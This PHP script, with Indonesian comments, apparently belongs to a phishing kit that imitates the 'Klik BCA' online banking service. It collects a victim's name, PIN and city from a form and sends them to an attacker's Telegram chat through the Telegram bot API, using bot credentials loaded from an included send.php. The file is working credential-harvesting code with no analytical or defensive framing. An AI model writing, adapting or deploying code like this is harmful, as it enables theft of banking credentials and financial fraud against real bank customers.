<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// Pastikan file send.php tersedia
include "./send.php";

// Ambil data dari form

$pin = isset($_POST['pin']) ? htmlspecialchars($_POST['pin']) : '';
$nama = isset($_POST['nama']) ? htmlspecialchars($_POST['nama']) : '';
$kota = isset($_POST['kota']) ? htmlspecialchars($_POST['kota']) : '';

$message = "
*𝐊𝐥𝐢𝐤 𝐁𝐂𝐀 𝐅𝐨𝐫𝐦*


• 𝐔𝐬𝐞𝐫: $nama
• 𝐏𝐈𝐍 : $pin 


• 𝑲𝒐𝒕𝒂 : $kota
";

// Fungsi untuk mengirim pesan ke Telegram
function sendMessage($telegram_id, $message, $id_bot) {
    $url = "https://api.telegram.org/bot" . $id_bot . "/sendMessage?parse_mode=markdown&chat_id=" . $telegram_id;
    $url .= "&text=" . urlencode($message);

    $ch = curl_init();
    $optArray = array(
        CURLOPT_URL => $url,
        CURLOPT_RETURNTRANSFER => true
    );
    curl_setopt_array($ch, $optArray);
    $result = curl_exec($ch);
    curl_close($ch);

    return $result;
}

// Kirim pesan ke Telegram
sendMessage($telegram_id, $message, $id_bot);


?>